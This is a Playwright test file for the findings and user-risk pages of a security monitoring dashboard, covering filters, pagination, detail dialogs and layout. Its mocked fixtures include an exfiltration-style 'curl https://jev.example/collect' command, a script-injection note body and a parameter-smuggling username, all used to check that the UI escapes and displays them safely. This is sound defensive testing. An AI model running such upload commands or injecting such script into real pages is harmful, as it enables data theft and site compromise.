import { emptyRiskCases } from "./fixtures/risk-cases";
import { test, expect, type Page } from "./dialog-fixture";

// Keep scrollbars visible so layout tests exercise their effect on content sizing.
test.use({ launchOptions: { ignoreDefaultArgs: ["--hide-scrollbars"] } });

const user = {
  id: "u",
  name: "Test operator",
  email: "test@example.invalid",
  roles: ["it_admin", "security_analyst", "security_leadership"],
  tenant: { id: "t", name: "Test tenant", slug: "test" },
};

const recent = new Date(Date.now() - 5 * 60 * 1000).toISOString();

const sensors = new Map<string, string>();
/** One stable sensor id per OS username, so a user's findings share a device unless overridden. */
function sensorFor(userName: string) {
  if (!sensors.has(userName)) sensors.set(userName, `30000000-0000-4000-8000-${String(sensors.size + 1).padStart(12, "0")}`);
  return sensors.get(userName)!;
}

function finding(
  id: string,
  severity: string,
  userName: string,
  status = "open",
  device: { hostname?: string; sensor_id?: string } = {},
) {
  return {
    id,
    title: `Finding ${id}`,
    severity,
    status,
    rule_name: "Destructive command",
    created_at: recent,
    sensor_id: device.sensor_id ?? sensorFor(userName),
    host: { hostname: device.hostname ?? (userName ? `${userName}-laptop` : ""), user: userName },
  };
}

async function mockApi(page: Page) {
  await page.route("**/api/v1/**", async (route) => {
    const path = new URL(route.request().url()).pathname;
    if (path.endsWith("auth/me")) return route.fulfill({ json: { user } });
    if (path.endsWith("/knowledge")) return route.fulfill({ json: { enabled: false, revision: 0, documents: [], updated_at: null } });
    if (path.endsWith("/risk-cases")) return route.fulfill({ json: emptyRiskCases() });
    if (path.endsWith("events/live")) return route.fulfill({ json: { items: [], cursor: "", more: false } });
    return route.fulfill({ json: { items: [], next_cursor: "" } });
  });
}

const investigationId = (index: number) => `10000000-0000-4000-8000-${String(index).padStart(12, "0")}`;
const unusualUsername = "DOMAIN\\JEV + admin&scope=all";

async function mockUserInvestigation(page: Page) {
  await mockApi(page);
  const rows = [
    { ...finding(investigationId(1), "critical", "alice"), title: "Upload to jev.example", summary: "A retained upload request needs review.", product: "codex", session_id: investigationId(20) },
    { ...finding(investigationId(2), "critical", "alice", "triaged"), title: "Retained session incident", summary: "Review the retained report and cited evidence.", investigation_job_id: investigationId(21), investigation_attempt_id: investigationId(22), snapshot_id: investigationId(23), session_id: investigationId(20) },
    finding(investigationId(3), "critical", "bob"),
    { ...finding(investigationId(4), "high", "alice"), title: "Imported history finding", historical: true },
    finding(investigationId(5), "critical", "alice", "resolved"),
    finding(investigationId(6), "critical", ""),
    finding(investigationId(7), "high", unusualUsername),
    { ...finding(investigationId(9), "medium", "carol"), title: "Medium finding outside the summary count" },
    { ...finding(investigationId(8), "critical", "alice"), title: "Older matching finding" },
  ];
  const requests: URL[] = [];
  await page.route("**/api/v1/findings**", (route) => {
    const url = new URL(route.request().url());
    requests.push(url);
    if (url.pathname.endsWith("/findings")) {
      const q = url.searchParams;
      const matches = rows.filter((f) => (!q.has("username") || f.host.user === q.get("username"))
        && (!q.has("account") || ("account" in f ? f.account : "") === q.get("account"))
        && (!q.has("sensor_id") || f.sensor_id === q.get("sensor_id"))
        && (!q.has("severity") || (q.get("severity") === "critical_high" ? ["critical", "high"].includes(f.severity) : f.severity === q.get("severity")))
        && (!q.has("status") || (q.get("status") === "active" ? ["open", "triaged"].includes(f.status) : f.status === q.get("status")))
        && (!q.has("source") || (q.get("source") === "incident" ? "investigation_job_id" in f : !("investigation_job_id" in f)))
        && (!q.has("historical") || ("historical" in f && f.historical) === (q.get("historical") === "true")));
      const start = q.has("cursor") ? 2 : 0;
      return route.fulfill({ json: { items: matches.slice(start, start + 2), next_cursor: start + 2 < matches.length ? "next" : "" } });
    }
    const selected = rows.find((f) => url.pathname.endsWith(`/${f.id}`));
    if (!selected) return route.fulfill({ status: 404, json: { error: { message: "Finding not found" } } });
    return route.fulfill({ json: { finding: { ...selected, account: "alice@example.test", resolution: "", assignee: null },
      events: [{ id: investigationId(30), kind: "command", time: recent, command: { text: "curl https://jev.example/collect", cwd: "/project" }, host: selected.host }],
      notes: [{ id: investigationId(31), author: { name: "Analyst" }, created_at: recent, body: "<script>window.badEvidence=true</script>\n" + "Review retained evidence. ".repeat(80) }], actions: [] } });
  });
  return requests;
}

test("a user-risk bookmark still links from user totals to the correct device findings", async ({ page }) => {
  await mockUserInvestigation(page);
  const sensor = sensorFor("alice");
  await page.route("**/api/v1/user-risk?group=identity", route => route.fulfill({ json: {
    total_findings: 1, items: [{
      user: "alice", kind: "os_user", sensor_id: sensor, hosts: ["alice-laptop"], users: ["alice"], accounts: [],
      total: 1, openTotal: 1, open: { critical: 1, high: 0, medium: 0, low: 0, info: 0 },
    }],
  } }));
  await page.goto("/user-risk?view=findings");
  const link = page.getByRole("link", { name: /View 1 critical findings for .*alice/ });
  await expect(link).toHaveAttribute("href",
    `/security-cases/findings?account=&username=alice&sensor_id=${sensor}&severity=critical&status=active`);
  const findings = page.waitForRequest("**/api/v1/findings?**");
  await link.click();
  expect((await findings).headers()["x-openaidr-page"]).toBe("/security-cases/findings");
  await expect(page.getByRole("button", { name: "Upload to jev.example", exact: true })).toBeVisible();
});

test("finding details reject a partial response or an unrelated finding and allow a retry", async ({ page }) => {
  await mockUserInvestigation(page);
  const id = investigationId(1);
  let attempt = 0;
  await page.route(`**/api/v1/findings/${id}`, async route => {
    if (++attempt === 1) return route.fulfill({ json: { items: [] } });
    if (attempt === 2) return route.fulfill({ json: {
      finding: finding(investigationId(2), "critical", "alice"), events: [], notes: [], actions: [],
    } });
    return route.fallback();
  });
  await page.goto(`/security-cases/findings?finding=${id}`);
  const detail = page.getByRole("dialog", { name: "Finding details" });
  for (let i = 1; i <= 2; i++) {
    await expect.poll(() => attempt).toBe(i);
    await expect(detail.getByRole("alert")).toContainText("Finding details do not match");
    await expect(detail.getByRole("button", { name: /^Delete/ })).toHaveCount(0);
    await detail.getByRole("button", { name: "Retry" }).click();
  }
  await expect(detail).toContainText("Upload to jev.example");
});

test("historical findings are badged, explained, and filtered by origin from the URL", async ({ page }) => {
  const requests = await mockUserInvestigation(page);
  await page.goto("/security-cases/findings?username=alice&historical=true");
  const table = page.getByRole("table");
  await expect(table.getByRole("row")).toHaveCount(2);
  const row = table.getByRole("row").nth(1);
  await expect(row).toContainText("Imported history finding");
  await expect(row.getByText("Historical", { exact: true })).toBeVisible();
  expect(requests.at(-1)!.searchParams.get("historical")).toBe("true");
  await expect(page.getByRole("button", { name: "Remove origin filter" })).toHaveText("Origin: Historical");
  await row.getByRole("button", { name: "Imported history finding", exact: true }).click();
  const detail = page.getByRole("dialog", { name: "Finding details" });
  await expect(detail.getByText("Historical", { exact: true })).toBeVisible();
  await expect(detail).toContainText("It sent no alert and does not start an investigation automatically.");
  if (process.env.OPENAIDR_HISTORICAL_SCREENSHOT) await page.screenshot({ path: `${process.env.OPENAIDR_HISTORICAL_SCREENSHOT}-finding.png` });
  await page.keyboard.press("Escape");

  // Live activity excludes the imported finding; removing the filter shows every origin.
  await page.getByRole("combobox", { name: "Origins" }).click();
  await page.getByRole("option", { name: "Live activity", exact: true }).click();
  await expect(page).toHaveURL(/historical=false/);
  await expect(table).not.toContainText("Imported history finding");
  await expect(table.getByText("Historical", { exact: true })).toHaveCount(0);
  await page.getByRole("button", { name: "Remove origin filter" }).click();
  await expect(page).not.toHaveURL(/historical=/);
  expect(requests.at(-1)!.searchParams.has("historical")).toBe(false);
  await page.goto("/security-cases/findings?historical=maybe");
  await expect(page.getByRole("alert").filter({ hasText: "This link contains an invalid finding filter or finding ID." })).toBeVisible();
});

test("User findings retain policy filters, pagination, evidence, and stale-state recovery", async ({ page }, info) => {
  const requests = await mockUserInvestigation(page);
  let release!: () => void;
  const pending = new Promise<void>((resolve) => { release = resolve; });
  let fail = false;
  await page.route("**/api/v1/findings?**", async (route) => {
    await pending;
    if (fail) return route.fulfill({ status: 503, json: { error: { message: "Policy findings unavailable" } } });
    return route.fallback();
  });
  await page.goto("/security-cases/findings?source=policy");
  // The region title changes when the severity filter changes.
  const policy = page.getByRole("region").filter({ has: page.getByRole("button", { name: "Refresh", exact: true }) });
  await expect(policy.getByText("Loading findings…", { exact: true })).toBeVisible();
  release();
  const upload = policy.getByRole("button", { name: "Upload to jev.example", exact: true });
  await expect(upload).toBeVisible();
  await expect(policy).not.toContainText("Retained session incident");
  await policy.getByRole("button", { name: "Load more", exact: true }).click();
  await expect(policy.getByRole("button", { name: `Finding ${investigationId(5)}`, exact: true })).toBeVisible();
  expect(requests.at(-1)?.searchParams.get("cursor")).toBe("next");
  for (const viewport of [{ width: 1440, height: 1080 }, { width: 390, height: 844 }]) {
    await page.setViewportSize(viewport);
    await policy.getByRole("button", { name: "Refresh", exact: true }).scrollIntoViewIfNeeded();
    await expect(policy.getByRole("button", { name: "Refresh", exact: true })).toBeInViewport();
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
    await page.screenshot({ path: info.outputPath(`user-risk-policy-findings-${viewport.width}.png`), fullPage: true, animations: "disabled" });
    await upload.click();
    const detail = page.getByRole("dialog", { name: "Finding details" });
    await expect(detail).toContainText("curl https://jev.example/collect");
    await expect(detail.getByRole("link", { name: "View session details" })).toHaveAttribute("href", `/sessions/${investigationId(20)}`);
    await detail.getByRole("button", { name: "Close", exact: true }).click();
  }
  await policy.locator("summary").filter({ hasText: "Edit filters" }).click();
  await policy.getByRole("combobox", { name: "Statuses" }).click();
  await page.getByRole("option", { name: "resolved", exact: true }).click();
  await expect(policy.getByRole("button", { name: `Finding ${investigationId(5)}`, exact: true })).toBeVisible();
  await expect(upload).toHaveCount(0);
  await policy.getByRole("combobox", { name: "Severities" }).click();
  await page.getByRole("option", { name: "high", exact: true }).click();
  await expect(policy.getByText("No findings match these filters", { exact: true })).toBeVisible();
  await policy.getByRole("combobox", { name: "Severities" }).click();
  await page.getByRole("option", { name: "critical", exact: true }).click();
  const resolved = policy.getByRole("button", { name: `Finding ${investigationId(5)}`, exact: true });
  await expect(resolved).toBeVisible();
  expect(requests.at(-1)?.searchParams.get("status")).toBe("resolved");
  expect(requests.at(-1)?.searchParams.get("severity")).toBe("critical");
  expect(requests.at(-1)?.searchParams.has("cursor")).toBe(false);
  expect(requests.filter((url) => url.pathname.endsWith("/findings")).every((url) => url.searchParams.get("source") === "policy")).toBe(true);
  fail = true;
  await policy.getByRole("button", { name: "Refresh", exact: true }).click();
  await expect(policy.getByRole("alert")).toContainText("Showing stale data");
  await expect(resolved).toBeVisible();
  fail = false;
  await policy.getByRole("button", { name: "Retry", exact: true }).click();
  await expect(policy.getByRole("alert")).toHaveCount(0);
  await expect(resolved).toBeVisible();
});

test("User findings retain URL filters, pagination, and evidence context", async ({ page }, info) => {
  const requests = await mockUserInvestigation(page);
  const device = `account=&username=alice&sensor_id=${sensorFor("alice")}`;
  await page.goto(`/security-cases/findings?${device}&severity=critical&status=active`);
  await expect(page.getByRole("link", { name: "Back to Security Cases", exact: true })).toHaveAttribute("href", "/security-cases");
  const results = page.getByRole("region", { name: "Critical findings for alice on alice-laptop", exact: true });
  await expect(page.getByRole("button", { name: "Remove device filter", exact: true })).toHaveText("Device: alice-laptop");
  await expect(page.getByRole("button", { name: "Remove account filter", exact: true })).toHaveText("Account: Not reported");
  await expect(results.getByRole("button", { name: "Upload to jev.example", exact: true })).toBeVisible();
  await expect(results.getByRole("button", { name: "Retained session incident", exact: true })).toBeVisible();
  await expect(results).toContainText("Policy finding");
  await expect(results).toContainText("Incident report");
  expect(requests.some((url) => url.searchParams.get("username") === "alice" && url.searchParams.get("account") === "" && url.searchParams.get("sensor_id") === sensorFor("alice")
    && url.searchParams.get("status") === "active" && url.searchParams.get("severity") === "critical" && !url.searchParams.has("source"))).toBe(true);
  await results.getByRole("button", { name: "Load more", exact: true }).click();
  await expect(results.getByRole("button", { name: "Older matching finding", exact: true })).toBeVisible();
  expect(requests.at(-1)?.searchParams.get("cursor")).toBe("next");
  const findingButton = results.getByRole("button", { name: "Upload to jev.example", exact: true });
  await findingButton.click();
  const detail = page.getByRole("dialog", { name: "Finding details" });
  await expect(detail).toContainText("curl https://jev.example/collect");
  await expect(detail.getByRole("link", { name: "View session details" })).toHaveAttribute("href", `/sessions/${investigationId(20)}`);
  await expect(page).toHaveURL(new RegExp(`finding=${investigationId(1)}`));
  expect(await page.evaluate(() => (window as unknown as { badEvidence?: boolean }).badEvidence)).toBeUndefined();
  await page.screenshot({ path: info.outputPath("user-finding-details.png"), animations: "disabled" });
  await page.keyboard.press("Escape");
  await expect(detail).toBeHidden();
  await expect(findingButton).toBeFocused();
  await expect(results.getByRole("button", { name: "Older matching finding", exact: true })).toBeVisible();
  await results.getByRole("button", { name: "Retained session incident", exact: true }).click();
  await expect(detail.getByRole("link", { name: "View retained session investigation" })).toHaveAttribute("href", new RegExp(`investigation=${investigationId(21)}.*attempt=${investigationId(22)}.*snapshot=${investigationId(23)}`));
  await page.reload();
  await expect(detail).toContainText("Retained session incident");
  await page.keyboard.press("Escape");
  await expect(detail).toBeHidden();
  await expect(page).not.toHaveURL(/finding=/);
  await results.getByRole("combobox", { name: "Sources" }).click();
  await page.getByRole("option", { name: "Policy findings", exact: true }).click();
  await expect(page).toHaveURL(/source=policy/);
  await expect(results.getByRole("button", { name: "Upload to jev.example", exact: true })).toBeVisible();
  await expect(results.getByRole("button", { name: "Retained session incident", exact: true })).toHaveCount(0);
  await page.goBack();
  await expect(results.getByRole("button", { name: "Retained session incident", exact: true })).toBeVisible();
  await results.getByRole("combobox", { name: "Statuses" }).click();
  await page.getByRole("option", { name: "false positive", exact: true }).click();
  await expect(results).toContainText("No findings match these filters");
  await page.getByRole("button", { name: "Remove status filter", exact: true }).click();
  await expect(results.getByRole("button", { name: "Upload to jev.example", exact: true })).toBeVisible();
  await page.getByRole("button", { name: "Clear all filters", exact: true }).click();
  await expect(page).toHaveURL(/\/security-cases\/findings$/);
  await expect(page.getByRole("region", { name: "Findings", exact: true })).toContainText("All users, severities, statuses, sources, and origins.");
});

test("User findings preserve exact and missing usernames on mobile and reject invalid links", async ({ page }, info) => {
  await page.setViewportSize({ width: 390, height: 720 });
  const requests = await mockUserInvestigation(page);
  // The Overview summary's critical and high count opens this combined filter.
  await page.goto("/security-cases/findings?status=active&severity=critical_high");
  await expect(page.getByRole("heading", { name: "Critical + High findings", exact: true })).toBeVisible();
  await expect(page.getByRole("button", { name: "Remove severity filter", exact: true })).toHaveText("Severity: Critical + High");
  await expect(page.getByText("Medium finding outside the summary count")).toHaveCount(0);
  expect(requests.at(-1)?.searchParams.get("severity")).toBe("critical_high");
  expect(requests.at(-1)?.searchParams.get("status")).toBe("active");
  await page.goto(`/security-cases/findings?account=&username=&sensor_id=${sensorFor("")}&severity=critical&status=active`);
  await expect(page.getByRole("region", { name: "Critical findings for unattributed users on unnamed device", exact: true })).toContainText("User not reported");
  expect(requests.at(-1)?.searchParams.get("username")).toBe("");
  await page.getByRole("link", { name: "Back to Security Cases", exact: true }).click();
  await expect(page).toHaveURL(/\/security-cases$/);
  await expect(page.getByRole("heading", { name: "Security Cases", exact: true })).toBeVisible();
  await page.goto(`/security-cases/findings?account=&username=${encodeURIComponent(unusualUsername)}&sensor_id=${sensorFor(unusualUsername)}&severity=high&status=active`);
  await expect(page.getByRole("heading", { name: `High findings for ${unusualUsername} on ${unusualUsername}-laptop`, exact: true })).toBeVisible();
  expect(new URL(page.url()).searchParams.get("username")).toBe(unusualUsername);
  await expect(page.getByRole("combobox", { name: "Statuses" })).toBeHidden();
  await page.locator("summary").filter({ hasText: "Edit filters" }).click();
  await page.getByRole("combobox", { name: "Severities" }).click();
  await page.getByRole("option", { name: "All severities", exact: true }).click();
  await expect(page.getByRole("combobox", { name: "Severities" })).toBeVisible();
  await page.getByRole("textbox", { name: "OS username", exact: true }).fill("alice");
  await page.getByRole("button", { name: "Apply user", exact: true }).click();
  // Applying a typed OS username drops the row's device and account scope.
  await expect(page.getByRole("heading", { name: "Findings for alice", exact: true })).toBeVisible();
  expect(new URL(page.url()).searchParams.has("sensor_id")).toBe(false);
  await page.locator("summary").filter({ hasText: "Edit filters" }).click();
  await expect(page.getByRole("combobox", { name: "Statuses" })).toBeHidden();
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390);
  await page.screenshot({ path: info.outputPath("user-findings-mobile.png"), fullPage: true, animations: "disabled" });
  await page.getByRole("button", { name: "Upload to jev.example", exact: true }).click();
  const detail = page.getByRole("dialog", { name: "Finding details" });
  await expect(detail).toContainText("No response actions recorded.");
  const scroller = detail.locator(".overflow-y-auto");
  await scroller.evaluate((element) => { element.scrollTop = element.scrollHeight; });
  await expect(detail.getByText("No response actions recorded.", { exact: true })).toBeInViewport();
  await expect(detail.getByRole("button", { name: "Close", exact: true })).toBeInViewport();
  expect(await scroller.evaluate((element) => element.scrollWidth <= element.clientWidth)).toBe(true);
  await page.setViewportSize({ width: 320, height: 480 });
  await expect(detail.getByRole("button", { name: "Close", exact: true })).toBeInViewport();
  expect(await scroller.evaluate((element) => element.scrollWidth <= element.clientWidth)).toBe(true);
  await detail.getByRole("button", { name: "Close", exact: true }).click();
  await expect(detail).toBeHidden();
  await expect(page).not.toHaveURL(/finding=/);
  const before = requests.length;
  await page.goto("/user-risk/findings?username=alice&severity=unsupported");
  await expect(page).toHaveURL(/\/security-cases\/findings\?username=alice&severity=unsupported$/);
  await expect(page.locator("main").getByRole("alert")).toContainText("invalid finding filter");
  expect(requests.length).toBe(before);
  await page.goto(`/security-cases/findings?finding=${investigationId(999)}`);
  await expect(detail.getByRole("alert")).toContainText("Finding not found");
});
